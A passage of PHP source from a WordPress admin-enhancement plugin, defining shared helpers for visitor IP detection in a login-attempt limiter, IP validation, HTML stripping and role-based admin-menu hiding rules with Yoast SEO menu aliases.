<?php

namespace ASENHA\Classes;
use WP_Query;

/**
 * Class that provides common methods used throughout the plugin
 *
 * @since 2.5.0
 */
class Common_Methods {

	/**
	 * Get IP of the current visitor/user. In use by at least the Limit Login Attempts feature.
	 * This takes a best guess of the visitor's actual IP address.
	 * Takes into account numerous HTTP proxy headers due to variations
	 * in how different ISPs handle IP addresses in headers between hops.
	 *
	 * @link https://stackoverflow.com/q/1634782
	 * @since 2.5.0
	 */
	public function get_user_ip_address( $return_type = 'ip', $for_which_module = 'limit-login-attempts' ) {
        $options = get_option( ASENHA_SLUG_U, array() );
        
        $ip_address_header = '';
        switch ( $for_which_module ) {
        	case 'limit-login-attempts':
		        $ip_address_header = isset( $options['limit_login_attempts_header_override'] ) ? trim( $options['limit_login_attempts_header_override'] ) : '';
		        break;

        	case 'password-protection':
		        $ip_address_header = isset( $options['password_protection_header_override'] ) ? trim( $options['password_protection_header_override'] ) : '';
		        break;
        }
		
		// Attempt to get IP address with the preferred header
		if ( ! empty( $ip_address_header ) 
			&& isset( $_SERVER[$ip_address_header] )
		) {
			// Check if multiple IP addresses exist in var
			$ip_list = explode( ',', $_SERVER[$ip_address_header] );

			if ( is_array( $ip_list ) && count( $ip_list ) > 1 ) {
				foreach ( $ip_list as $ip ) {
					switch ( $return_type ) {
						case 'ip':
							if ( $this->is_ip_valid( trim( $ip ) ) ) {
								return sanitize_text_field( trim( $ip ) );
							} else {
								return '0.0.0.0'; // placeholder IP address
							}
							break;

						case 'header':
							return $ip_address_header . ' (multiple IP addresses)';
							break;
					}
				}
			} else {
				switch ( $return_type ) {
					case 'ip':
						if ( $this->is_ip_valid( trim( $_SERVER[$ip_address_header] ) ) ) {
							return sanitize_text_field( $_SERVER[$ip_address_header] );
						} else {
							return '0.0.0.0'; // placeholder IP address
						}
						break;

					case 'header':
						return $ip_address_header;
						break;
				}
			}
		}
			
		// The following request headers can be modified by user or attacker when sending a request, so, will bypass an already blocked IP
		// 'HTTP_CLIENT_IP', 'CF_CONNECTING_IP', 'HTTP_CF_CONNECTING_IP', 'HTTP_CF_CONNECTING_IP', 'TRUE_CLIENT_IP', 'HTTP_TRUE_CLIENT_IP', 'HTTP_X_FORWARDED', 'HTTP_X_CLUSTER_CLIENT_IP', 'HTTP_X_FORWARDED', 'HTTP_X_CLUSTER_CLIENT_IP', 'HTTP_FORWARDED_FOR', 'HTTP_FORWARDED'
		// Reported as security vulnerability in ASE <= v7.6.7.1 -- Limit Login Attempt Bypass via IP Spoofing

		// Return unreliable but unspoofable IP address coming from the $_SERVER global as the default / fallback
		switch ( $return_type ) {
			case 'ip':
				if ( $this->is_ip_valid( trim( $_SERVER['REMOTE_ADDR'] ) ) ) {
					return sanitize_text_field( $_SERVER['REMOTE_ADDR'] );
				} else {
					return '0.0.0.0'; // placeholder IP address
				}
				break;
			case 'header':
				return 'REMOTE_ADDR';
				break;
		}
	}
	
	/**
	 * Check if the supplied IP address is valid or not
	 * 
	 * @param  string  $ip an IP address
	 * @link https://stackoverflow.com/q/1634782
	 * @return boolean		true if supplied address is valid IP, and false otherwise
	 */
	public function is_ip_valid( $ip ) {
		if ( empty( $ip ) ) {
			return false;
		}
		
		// Ref: https://www.php.net/manual/en/filter.filters.validate.php
		// Ref: https://www.php.net/manual/en/filter.constants.php#constant.filter-validate-ip
		// No need to specify which IP type to filter/check, e.g. filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4 )
		// This should check for both IPv4 and IPv6 addresses
		if ( false === filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4 ) 
			&& false === filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6 )
		) {
			return false;
		} 
		
		if ( false !== filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4 ) 
			|| false !== filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6 )
		) {
			return true;
		}		
	}

	/**
	 * Convert number of seconds into hours, minutes, seconds. In use by at least the Limit Login Attempts feature.
	 *
	 * @since 2.5.0
	 */
	public function seconds_to_period( $seconds, $conversion_type ) {

	    $period_start = new \DateTime('@0');
	    $period_end = new \DateTime("@$seconds");

	    if ( $conversion_type == 'to-days-hours-minutes-seconds' ) {

		    return $period_start->diff($period_end)->format('%a days, %h hours, %i minutes and %s seconds');

	    } elseif ( $conversion_type == 'to-hours-minutes-seconds' ) {

		    return $period_start->diff($period_end)->format('%h hours, %i minutes and %s seconds');

	    } elseif ( $conversion_type == 'to-minutes-seconds' ) {

		    return $period_start->diff($period_end)->format('%i minutes and %s seconds');

	    } else {

		    return $period_start->diff($period_end)->format('%a days, %h hours, %i minutes and %s seconds');

	    }

	}

	/**
	 * Remove html tags and content inside the tags from a string
	 *
	 * When the entire title is a wrapper element (e.g. SureCart
	 * `<span class="sc-menu-divider">Dashboard</span>`), the inner text is
	 * recovered so AMO sortables are not blank. Badge/count spans after real
	 * title text (e.g. Learn 22) stay stripped.
	 *
	 * @since 3.0.3
	 */
	public function strip_html_tags_and_content( $string ) {

		// Strip HTML tags and content inside them. Ref: https://stackoverflow.com/a/39320168
		if ( ! is_null( $string ) ) {
			$original = $string;
			if ( false === strpos( $string, 'fs-submenu-item' ) 
			// Exclude submenu items added by Freemius as they look like <span class="fs-submenu-item">Submenu Title</span>
			// which will cause the submenu item to have no title in Admin Menu Organizer sortables
			) {
				$string = preg_replace('@<(\w+)\b.*?>.*?</\1>@si', '', $string);
			}

	        // Strip any remaining HTML or PHP tags
	        $string = strip_tags( $string );

			if ( '' === trim( (string) $string ) ) {
				$string = $this->extract_readable_text_from_html( $original );
			}
		}

        return $string;

	}

	/**
	 * Extract readable text from a string that may contain HTML.
	 *
	 * Unlike strip_html_tags_and_content(), this method keeps the text inside tags,
	 * e.g. it will turn `<span><img ...>Paymattic</span>` into `Paymattic`.
	 *
	 * @since 8.0.2
	 *
	 * @param string|null $html A string that may contain HTML.
	 * @return string Readable plain text (may be empty).
	 */
	public function extract_readable_text_from_html( $html ) {
		if ( null === $html ) {
			return '';
		}

		$text = wp_strip_all_tags( (string) $html, true );

		$charset = get_bloginfo( 'charset' );
		if ( empty( $charset ) ) {
			$charset = 'UTF-8';
		}

		$text = html_entity_decode( $text, ENT_QUOTES, $charset );
		$text = preg_replace( '/\s+/u', ' ', $text );

		return trim( $text );
	}

	/**
	 * Decode Admin Menu Organizer visibility rules stored in options.
	 *
	 * Values are normally JSON strings but may be array or stdClass (e.g. imports, filters).
	 * Avoids passing non-strings to json_decode() on PHP 8+.
	 *
	 * @since 8.8.1
	 *
	 * @param mixed $stored Raw option fragment.
	 * @return array Associative array of rules, or empty array.
	 */
	public function decode_amo_visibility_rules_option_value__premium_only( $stored ) {
		if ( is_array( $stored ) ) {
			return $stored;
		}

		if ( is_object( $stored ) ) {
			$encoded = wp_json_encode( $stored );
			if ( ! is_string( $encoded ) || '' === $encoded ) {
				return array();
			}
			$stored = $encoded;
		}

		if ( ! is_string( $stored ) || '' === trim( $stored ) ) {
			return array();
		}

		$decoded = json_decode( wp_unslash( $stored ), true );

		return is_array( $decoded ) ? $decoded : array();
	}
	
	/**
	 * Yoast SEO top-level menu CSS IDs that map to the same menu across roles.
	 *
	 * Administrators get toplevel_page_wpseo_dashboard. Non-administrators
	 * (Editors, SEO Managers, SEO Editors) get toplevel_page_wpseo_page_academy
	 * (newer Yoast) or toplevel_page_wpseo_workouts (older Yoast).
	 *
	 * @since 8.9.1
	 *
	 * @return array {
	 *     @type string   $canonical Canonical menu ID (administrator).
	 *     @type string[] $aliases   Non-administrator menu IDs.
	 * }
	 */
	public function get_yoast_seo_menu_id_aliases() {
		return array(
			'canonical' => 'toplevel_page_wpseo_dashboard',
			'aliases'   => array(
				'toplevel_page_wpseo_page_academy',
				'toplevel_page_wpseo_workouts',
			),
		);
	}

	/**
	 * Yoast SEO admin page URL fragments that map across roles.
	 *
	 * @since 8.9.1
	 *
	 * @return array {
	 *     @type string   $canonical Canonical page slug (administrator).
	 *     @type string[] $aliases   Non-administrator page slugs.
	 * }
	 */
	public function get_yoast_seo_url_fragment_aliases() {
		return array(
			'canonical' => 'wpseo_dashboard',
			'aliases'   => array(
				'wpseo_page_academy',
				'wpseo_workouts',
			),
		);
	}

	/**
	 * Whether a saved menu ID matches a live menu ID, including Yoast dual-ID aliases.
	 *
	 * @since 8.9.1
	 *
	 * @param string $saved_id Menu ID from stored hide rules.
	 * @param string $live_id  Menu ID from the current user's $menu.
	 * @return bool
	 */
	public function menu_ids_match_with_yoast_alias__premium_only( $saved_id, $live_id ) {
		if ( $saved_id === $live_id ) {
			return true;
		}

		$yoast = $this->get_yoast_seo_menu_id_aliases();

		return ( $yoast['canonical'] === $saved_id && in_array( $live_id, $yoast['aliases'], true ) );
	}

	/**
	 * Whether a saved URL fragment matches a live one, including Yoast aliases.
	 *
	 * @since 8.9.1
	 *
	 * @param string $saved_fragment Fragment from stored hide rules.
	 * @param string $live_fragment  Fragment from the current admin page.
	 * @return bool
	 */
	public function url_fragments_match_with_yoast_alias__premium_only( $saved_fragment, $live_fragment ) {
		if ( $saved_fragment === $live_fragment ) {
			return true;
		}

		$yoast = $this->get_yoast_seo_url_fragment_aliases();

		return ( $yoast['canonical'] === $saved_fragment && in_array( $live_fragment, $yoast['aliases'], true ) );
	}

	/**
	 * Append Yoast non-admin menu ID aliases when the canonical ID is present.
	 *
	 * @since 8.9.1
	 *
	 * @param array $menu_ids Indexed list of menu IDs.
	 * @return array
	 */
	public function expand_yoast_seo_menu_id_aliases( $menu_ids ) {
		if ( ! is_array( $menu_ids ) || empty( $menu_ids ) ) {
			return $menu_ids;
		}

		$yoast = $this->get_yoast_seo_menu_id_aliases();

		if ( in_array( $yoast['canonical'], $menu_ids, true ) ) {
			foreach ( $yoast['aliases'] as $alias ) {
				if ( ! in_array( $alias, $menu_ids, true ) ) {
					$menu_ids[] = $alias;
				}
			}
		}

		return $menu_ids;
	}

	/**
	 * Append Yoast non-admin URL fragment aliases when the canonical fragment is present.
	 *
	 * @since 8.9.1
	 *
	 * @param array $fragments Indexed list of URL fragments.
	 * @return array
	 */
	public function expand_yoast_seo_url_fragment_aliases__premium_only( $fragments ) {
		if ( ! is_array( $fragments ) || empty( $fragments ) ) {
			return $fragments;
		}

		$yoast = $this->get_yoast_seo_url_fragment_aliases();

		if ( in_array( $yoast['canonical'], $fragments, true ) ) {
			foreach ( $yoast['aliases'] as $alias ) {
				if ( ! in_array( $alias, $fragments, true ) ) {
					$fragments[] = $alias;
				}
			}
		}

		return $fragments;
	}

	/**
	 * Copy Yoast dashboard always-hide rules onto alias menu ID keys at apply time.
	 *
	 * Stored rules use toplevel_page_wpseo_dashboard; Editors see
	 * toplevel_page_wpseo_page_academy (or older toplevel_page_wpseo_workouts).
	 *
	 * @since 8.9.1
	 *
	 * @param array $menu_always_hidden Decoded custom_menu_always_hidden rules.
	 * @return array
	 */
	public function expand_yoast_seo_always_hidden_rules__premium_only( $menu_always_hidden ) {
		if ( ! is_array( $menu_always_hidden ) || empty( $menu_always_hidden ) ) {
			return $menu_always_hidden;
		}

		$yoast = $this->get_yoast_seo_menu_id_aliases();
		$canonical_transformed = $this->transform_menu_item_id( $yoast['canonical'] );
		$canonical_info = null;

		if ( isset( $menu_always_hidden[ $canonical_transformed ] ) && is_array( $menu_always_hidden[ $canonical_transformed ] ) ) {
			$canonical_info = $menu_always_hidden[ $canonical_transformed ];
		} elseif ( isset( $menu_always_hidden[ $yoast['canonical'] ] ) && is_array( $menu_always_hidden[ $yoast['canonical'] ] ) ) {
			$canonical_info = $menu_always_hidden[ $yoast['canonical'] ];
		} else {
			foreach ( $menu_always_hidden as $key => $info ) {
				if ( is_array( $info ) && $this->restore_menu_item_id( $key ) === $yoast['canonical'] ) {
					$canonical_info = $info;
					break;
				}
			}
		}

		if ( ! is_array( $canonical_info ) ) {
			return $menu_always_hidden;
		}

		foreach ( $yoast['aliases'] as $alias ) {
			$alias_transformed = $this->transform_menu_item_id( $alias );
			if ( ! isset( $menu_always_hidden[ $alias_transformed ] ) && ! isset( $menu_always_hidden[ $alias ] ) ) {
				$menu_always_hidden[ $alias_transformed ] = $canonical_info;
			}
		}

		return $menu_always_hidden;
	}

	/**
	 * Whether a live menu CSS ID or slug matches a saved Yoast hide rule identity.
	 *
	 * @since 8.9.1
	 *
	 * @param string $saved_id     Restored saved menu CSS ID.
	 * @param string $live_menu_id Live menu CSS ID from $menu[5] (or slug for separators).
	 * @param string $live_slug    Live menu slug from $menu[2].
	 * @return bool
	 */
	public function yoast_seo_menu_identity_matches__premium_only( $saved_id, $live_menu_id, $live_slug = '' ) {
		if ( $this->menu_ids_match_with_yoast_alias__premium_only( $saved_id, $live_menu_id ) ) {
			return true;
		}

		$yoast_menu = $this->get_yoast_seo_menu_id_aliases();
		$yoast_frags = $this->get_yoast_seo_url_fragment_aliases();

		if ( $yoast_menu['canonical'] !== $saved_id ) {
			return false;
		}

		if ( '' !== $live_slug && $this->url_fragments_match_with_yoast_alias__premium_only( $yoast_frags['canonical'], $live_slug ) ) {
			return true;
		}

		return false;
	}

	/**
	 * Whether the live menu item is a Yoast non-admin alias (CSS ID or slug).
	 *
	 * @since 8.9.1
	 *
	 * @param string $live_menu_id Live menu CSS ID.
	 * @param string $live_slug    Live menu slug.
	 * @return bool
	 */
	public function is_yoast_seo_alias_menu_item__premium_only( $live_menu_id, $live_slug = '' ) {
		$yoast_menu = $this->get_yoast_seo_menu_id_aliases();
		$yoast_frags = $this->get_yoast_seo_url_fragment_aliases();

		if ( in_array( $live_menu_id, $yoast_menu['aliases'], true ) ) {
			return true;
		}

		if ( '' !== $live_slug && in_array( $live_slug, $yoast_frags['aliases'], true ) ) {
			return true;
		}

		return false;
	}

	/**
	 * Get menu hidden by toggle
	 * 
	 * @since 5.1.0
	 */
	public function get_menu_hidden_by_toggle() {

		$menu_hidden_by_toggle = array();

        $options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
        $options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();

        if ( bwasenha_fs()->can_use_premium_code__premium_only() ) {

			if ( array_key_exists( 'custom_menu_always_hidden', $options ) ) {
				$menu_always_hidden = isset( $options['custom_menu_always_hidden'] ) ? $options['custom_menu_always_hidden'] : '';
				$menu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $menu_always_hidden );
				
				if ( ! empty( $menu_always_hidden ) ) {
					foreach( $menu_always_hidden as $menu_id => $hidden_info ) {
						if ( isset( $hidden_info['hide_by_toggle'] ) 
							&& $hidden_info['hide_by_toggle'] 
							) {
							// Exclude menu items that are set to always be hidden
							if ( isset( $hidden_info['always_hide_for'] ) 
								&& ( $hidden_info['always_hide_for'] == 'all-roles' )
								) {
								// Do nothing
							} else {
									$menu_hidden_by_toggle[] = $this->restore_menu_item_id( $menu_id );							
							}
						}
					}
				}
			}

		} else {

			if ( array_key_exists( 'custom_menu_hidden', $options ) ) {
				$menu_hidden = $options['custom_menu_hidden'];
				$menu_hidden = explode( ',', $menu_hidden );
				$menu_hidden_by_toggle = array();
				foreach ( $menu_hidden as $menu_id ) {
					$menu_hidden_by_toggle[] = $this->restore_menu_item_id( $menu_id );
				}
			}       	

		}

		// Yoast SEO uses different menu IDs for admins vs non-admins; apply the same toggle-hide rules to both.
		$menu_hidden_by_toggle = $this->expand_yoast_seo_menu_id_aliases( $menu_hidden_by_toggle );

		// Also include Yoast page slugs so slug-based matching works for alias menus.
		$yoast_menu = $this->get_yoast_seo_menu_id_aliases();
		$yoast_menu_ids = array_merge( array( $yoast_menu['canonical'] ), $yoast_menu['aliases'] );
		if ( ! empty( array_intersect( $yoast_menu_ids, $menu_hidden_by_toggle ) ) ) {
			$yoast_frags = $this->get_yoast_seo_url_fragment_aliases();
			$frag_list = array_merge( array( $yoast_frags['canonical'] ), $yoast_frags['aliases'] );
			foreach ( $frag_list as $frag ) {
				if ( ! in_array( $frag, $menu_hidden_by_toggle, true ) ) {
					$menu_hidden_by_toggle[] = $frag;
				}
			}
		}

		return $menu_hidden_by_toggle;

	}

	/**
	 * Get menu hidden by toggle
	 * 
	 * @since 6.9.13
	 */
	public function get_submenu_hidden_by_toggle__premium_only() {
		$submenu_hidden_by_toggle = array();
        $options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
        $options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();

		if ( array_key_exists( 'custom_submenu_always_hidden', $options ) ) {
			$submenu_always_hidden = isset( $options['custom_submenu_always_hidden'] ) ? $options['custom_submenu_always_hidden'] : '';
			$submenu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $submenu_always_hidden );
			
			if ( ! empty( $submenu_always_hidden ) ) {
				foreach( $submenu_always_hidden as $submenu_id => $hidden_info ) {
					if ( isset( $hidden_info['hide_by_toggle'] ) 
						&& $hidden_info['hide_by_toggle'] 
					) {
						// Exclude menu items that are set to always be hidden for all roles
						if ( isset( $hidden_info['always_hide'] )
							&& $hidden_info['always_hide']
							&& isset( $hidden_info['always_hide_for'] ) 
							&& ( $hidden_info['always_hide_for'] == 'all-roles' )
						) {
							// Do nothing
						} else {
								$submenu_hidden_by_toggle[] = $this->restore_menu_item_id( $submenu_id );							
						}
					}
				}
			}
		}

		return $submenu_hidden_by_toggle;
	}

	/**
	 * Get user capabilities for which the "Show All/Less" menu toggle should be shown for
	 * 
	 * @since 5.1.0
	 */
	public function get_user_capabilities_to_show_menu_toggle_for() {
		
		global $menu, $submenu;

		$menu_always_hidden = array();
		$user_capabilities_menus_are_hidden_for = array();
		
		$menu_hidden_by_toggle = $this->get_menu_hidden_by_toggle(); // indexed array
		
		foreach( $menu as $menu_key => $menu_info ) {
			foreach( $menu_hidden_by_toggle as $hidden_menu_id ) {
				if ( false !== strpos( $menu_info[4], 'wp-menu-separator' ) ) {
					$menu_item_id = $menu_info[2];
				} else {
					$menu_item_id = $menu_info[5];
				}

				if ( $menu_item_id == $hidden_menu_id ) {
					$user_capabilities_menus_are_hidden_for[] = $menu_info[1];
				}
			}
		}

		// Also check custom menu items that might not be in $menu array yet
		if ( bwasenha_fs()->can_use_premium_code__premium_only() ) {
			$options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
			$options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();
			$custom_menu_items = isset( $options['custom_menu_new_items'] ) ? $options['custom_menu_new_items'] : '';
			
			if ( is_string( $custom_menu_items ) && ! empty( $custom_menu_items ) ) {
				$custom_menu_items = json_decode( $custom_menu_items, true );
				
				if ( is_array( $custom_menu_items ) && ! empty( $custom_menu_items ) ) {
					foreach( $custom_menu_items as $item_id => $item_info ) {
						// Check if this custom menu is in the hidden by toggle list
						foreach( $menu_hidden_by_toggle as $hidden_menu_id ) {
							if ( $item_id == $hidden_menu_id ) {
								// Only add parent menu items (not submenus)
								if ( ! isset( $item_info['parent_id'] ) || empty( $item_info['parent_id'] ) ) {
									$capability = isset( $item_info['capability'] ) ? $item_info['capability'] : 'manage_options';
									$user_capabilities_menus_are_hidden_for[] = $capability;
								}
								break;
							}
						}
					}
				}
			}
		}

		if ( bwasenha_fs()->can_use_premium_code__premium_only() ) {
	        $submenu_hidden_by_toggle = $this->get_submenu_hidden_by_toggle__premium_only();

			foreach( $submenu as $submenu_key => $submenu_items ) {
				foreach( $submenu_items as $submenu_item_key => $submenu_info ) {
					foreach( $submenu_hidden_by_toggle as $hidden_submenu_id ) {
		                if ( isset( $submenu_info[0] ) ) {
		                    $sanitized_submenu_title = sanitize_title( $submenu_info[0] );
		                } else {
		                    $sanitized_submenu_title = '';
		                }
		                
		                $submenu_url_fragment = isset( $submenu_info[2] ) ? $submenu_info[2] : '';
						$submenu_url_fragment_length = strlen( $submenu_url_fragment );

						$submenu_item_id = $submenu_key . '_-_' . $sanitized_submenu_title .'-_-' . $submenu_url_fragment_length;// e.g. index.php_-_site-options-_-24

						if ( $submenu_item_id == $hidden_submenu_id ) {
							$user_capabilities_menus_are_hidden_for[] = $submenu_info[1];
						}
					}
				}
			}
			
			// Also check custom submenu items that might not be in $submenu array yet
			// Reuse $options from above if already set, otherwise get it
			if ( ! isset( $options ) ) {
				$options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
				$options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();
			}
			$custom_menu_items = isset( $options['custom_menu_new_items'] ) ? $options['custom_menu_new_items'] : '';
			
			if ( is_string( $custom_menu_items ) && ! empty( $custom_menu_items ) ) {
				$custom_menu_items = json_decode( $custom_menu_items, true );
				
				if ( is_array( $custom_menu_items ) && ! empty( $custom_menu_items ) ) {
					foreach( $custom_menu_items as $item_id => $item_info ) {
						// Check if this is a submenu item (has parent_id)
						if ( isset( $item_info['parent_id'] ) && ! empty( $item_info['parent_id'] ) ) {
							// Construct the combination ID format used for submenu hiding
							// Format: parent_id_-_sanitized-title_-_url-fragment-length
							// The url_fragment is the submenu slug (item_id), not the target URL
							$parent_id = $item_info['parent_id'];
							$title = isset( $item_info['title'] ) ? $item_info['title'] : '';
							$sanitized_title = sanitize_title( $title );
							$submenu_slug = $item_id; // e.g., 'custom-submenu-1'
							$submenu_slug_length = strlen( $submenu_slug );
							$submenu_item_id_combination = $parent_id . '_-_' . $sanitized_title . '-_-' . $submenu_slug_length;
							
							// Check if this custom submenu combination ID is in the hidden by toggle list
							foreach( $submenu_hidden_by_toggle as $hidden_submenu_id ) {
								if ( $submenu_item_id_combination == $hidden_submenu_id ) {
									$capability = isset( $item_info['capability'] ) ? $item_info['capability'] : 'manage_options';
									$user_capabilities_menus_are_hidden_for[] = $capability;
									break;
								}
							}
						}
					}
				}
			}
		}
		
		$user_capabilities_menus_are_hidden_for = array_unique( $user_capabilities_menus_are_hidden_for );

		return $user_capabilities_menus_are_hidden_for; // indexed array
	}

	/**
	 * Get user roles menu is hidden for
	 * 
	 * @since 5.1.0
	 */
	public function get_roles_menu_is_hidden_for__premium_only( $menu_item_id, $is_parent_menu ) {
		$roles_menu_is_hidden_for = array();

        $options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
        $options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();
		
		// For parent menu items
		if ( $is_parent_menu ) {
			$menu_always_hidden = isset( $options['custom_menu_always_hidden'] ) ? $options['custom_menu_always_hidden'] : '';
			$menu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $menu_always_hidden );

			foreach( $menu_always_hidden as $menu_id => $hidden_info ) {
				if ( $menu_id == $menu_item_id ) {
					if ( isset( $hidden_info['which_roles'] ) && ! empty( $hidden_info['which_roles'] ) ) {
						$which_roles = $hidden_info['which_roles'];
						$roles_menu_is_hidden_for = array_values( $hidden_info['which_roles'] );
					}				
				}
			}
		} 
		
		// For submenu items
		if ( ! $is_parent_menu ) {
			$submenu_always_hidden = isset( $options['custom_submenu_always_hidden'] ) ? $options['custom_submenu_always_hidden'] : '';
			$submenu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $submenu_always_hidden );

			foreach( $submenu_always_hidden as $submenu_id => $hidden_info ) {
				if ( $submenu_id == $menu_item_id ) {
					if ( isset( $hidden_info['which_roles'] ) && ! empty( $hidden_info['which_roles'] ) ) {
						$which_roles = $hidden_info['which_roles'];
						$roles_menu_is_hidden_for = array_values( $hidden_info['which_roles'] );
					}				
				}
			}			
		}
		
		return $roles_menu_is_hidden_for;		
	}

	/**
	 * Get user IDs that should always see a menu item.
	 *
	 * @since 8.8.0
	 *
	 * @param string $menu_item_id   Menu item ID in stored/transformed format.
	 * @param bool   $is_parent_menu Whether this is a parent menu item.
	 * @return array
	 */
	public function get_user_ids_menu_is_always_shown_for__premium_only( $menu_item_id, $is_parent_menu ) {
		$user_ids = array();

		$options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
		$options = isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array();

		if ( $is_parent_menu ) {
			$menu_always_hidden = isset( $options['custom_menu_always_hidden'] ) ? $options['custom_menu_always_hidden'] : '';
			$menu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $menu_always_hidden );

			if ( is_array( $menu_always_hidden ) && isset( $menu_always_hidden[ $menu_item_id ]['always_show_for_users'] ) ) {
				$user_ids = $this->sanitize_user_ids__premium_only( $menu_always_hidden[ $menu_item_id ]['always_show_for_users'] );
			}
		}

		if ( ! $is_parent_menu ) {
			$submenu_always_hidden = isset( $options['custom_submenu_always_hidden'] ) ? $options['custom_submenu_always_hidden'] : '';
			$submenu_always_hidden = $this->decode_amo_visibility_rules_option_value__premium_only( $submenu_always_hidden );

			if ( is_array( $submenu_always_hidden ) && isset( $submenu_always_hidden[ $menu_item_id ]['always_show_for_users'] ) ) {
				$user_ids = $this->sanitize_user_ids__premium_only( $submenu_always_hidden[ $menu_item_id ]['always_show_for_users'] );
			}
		}

		return $user_ids;
	}

	/**
	 * Sanitize a list of user IDs.
	 *
	 * @since 8.8.0
	 *
	 * @param mixed $user_ids Array of user IDs.
	 * @return array
	 */
	public function sanitize_user_ids__premium_only( $user_ids ) {
		if ( ! is_array( $user_ids ) ) {
			return array();
		}

		$user_ids = array_map( 'absint', $user_ids );
		$user_ids = array_filter( $user_ids );

		return array_values( array_unique( $user_ids ) );
	}

	/**
	 * Format a user label for AMO exclusion selects.
	 *
	 * @since 8.8.0
	 *
	 * @param \WP_User $user User object.
	 * @return string
	 */
	public function format_user_label_for_menu_visibility__premium_only( $user ) {
		if ( ! ( $user instanceof \WP_User ) ) {
			return '';
		}

		$wp_roles = wp_roles();
		$user_role_names = array();

		if ( isset( $user->roles ) && is_array( $user->roles ) ) {
			foreach ( $user->roles as $role_slug ) {
				if ( isset( $wp_roles->role_names[ $role_slug ] ) ) {
					$user_role_names[] = translate_user_role( $wp_roles->role_names[ $role_slug ] );
				}
			}
		}

		$user_role_names = array_filter( $user_role_names );
		$user_roles = ! empty( $user_role_names ) ? implode( ', ', $user_role_names ) : __( 'No role', 'admin-site-enhancements' );
		$display_name = ! empty( $user->display_name ) ? $user->display_name : $user->user_login;

		return sprintf(
			/* translators: 1: display name, 2: username, 3: comma-separated user roles */
			__( '%1$s (%2$s) - %3$s', 'admin-site-enhancements' ),
			$display_name,
			$user->user_login,
			$user_roles
		);
	}

	/**
	 * Determine whether a menu item should be hidden for the given user.
	 *
	 * @since 8.8.0
	 *
	 * @param array          $hiding_info Menu hiding rule data.
	 * @param \WP_User|int   $user        User object or user ID. Defaults to current user.
	 * @return bool
	 */
	public function menu_item_is_hidden_for_user__premium_only( $hiding_info, $user = 0 ) {
		if ( ! is_array( $hiding_info ) || empty( $hiding_info['always_hide'] ) ) {
			return false;
		}

		if ( $user instanceof \WP_User ) {
			$current_user = $user;
		} elseif ( absint( $user ) > 0 ) {
			$current_user = get_userdata( absint( $user ) );
		} else {
			$current_user = wp_get_current_user();
		}

		if ( ! ( $current_user instanceof \WP_User ) || 0 === (int) $current_user->ID ) {
			return false;
		}

		$always_show_for_users = isset( $hiding_info['always_show_for_users'] ) ? $this->sanitize_user_ids__premium_only( $hiding_info['always_show_for_users'] ) : array();
		if ( in_array( (int) $current_user->ID, $always_show_for_users, true ) ) {
			return false;
		}

		$always_hide_for = isset( $hiding_info['always_hide_for'] ) ? $hiding_info['always_hide_for'] : '';
		$which_roles = isset( $hiding_info['which_roles'] ) && is_array( $hiding_info['which_roles'] ) ? array_values( $hiding_info['which_roles'] ) : array();
		$current_user_roles = isset( $current_user->roles ) && is_array( $current_user->roles ) ? array_values( $current_user->roles ) : array();

		if ( 'all-roles' === $always_hide_for ) {
			return true;
		}

		if ( empty( $which_roles ) ) {
			return false;
		}

		$intersecting_roles = array_intersect( $current_user_roles, $which_roles );

		if ( 'all-roles-except' === $always_hide_for ) {
			return empty( $intersecting_roles );
		}

		if ( 'selected-roles' === $always_hide_for ) {
			return ! empty( $intersecting_roles );
		}

		return false;
	}
	
	/**
	 * Collect currently registered parent and submenu URL fragments from $menu / $submenu.
	 *
	 * Used to detect orphaned AMO Always Hide rules left behind after third-party menu
	 * restructures (e.g. Elementor v3 → v4 moving Fonts/Code out of WP $submenu).
	 *
	 * @since 8.9.2
	 *
	 * @return array Unique list of menu/submenu slug strings.
	 */
	public function get_registered_admin_menu_url_fragments__premium_only() {
		global $menu, $submenu;

		$fragments = array();

		if ( is_array( $menu ) ) {
			foreach ( $menu as $menu_item ) {
				if ( isset( $menu_item[2] ) && is_string( $menu_item[2] ) && '' !== $menu_item[2] ) {
					$fragments[] = $menu_item[2];
				}
			}
		}

		if ( is_array( $submenu ) ) {
			foreach ( $submenu as $parent_slug => $submenu_items ) {
				if ( is_string( $parent_slug ) && '' !== $parent_slug ) {
					$fragments[] = $parent_slug;
				}

				if ( ! is_array( $submenu_items ) ) {
					continue;
				}

				foreach ( $submenu_items as $submenu_item ) {
					if ( isset( $submenu_item[2] ) && is_string( $submenu_item[2] ) && '' !== $submenu_item[2] ) {
						$fragments[] = $submenu_item[2];
					}
				}
			}
		}

		return array_values( array_unique( $fragments ) );
	}

	/**
	 * Whether a menu URL fragment is still registered in the current admin menu tree.
	 *
	 * @since 8.9.2
	 *
	 * @param string $menu_url_fragment Menu or submenu slug.
	 * @param array  $registered_fragments Optional precomputed list from get_registered_admin_menu_url_fragments__premium_only().
	 * @return bool
	 */
	public function menu_url_fragment_is_registered__premium_only( $menu_url_fragment, $registered_fragments = null ) {
		$menu_url_fragment = is_string( $menu_url_fragment ) ? $menu_url_fragment : '';

		if ( '' === $menu_url_fragment ) {
			return false;
		}

		if ( ! is_array( $registered_fragments ) ) {
			$registered_fragments = $this->get_registered_admin_menu_url_fragments__premium_only();
		}

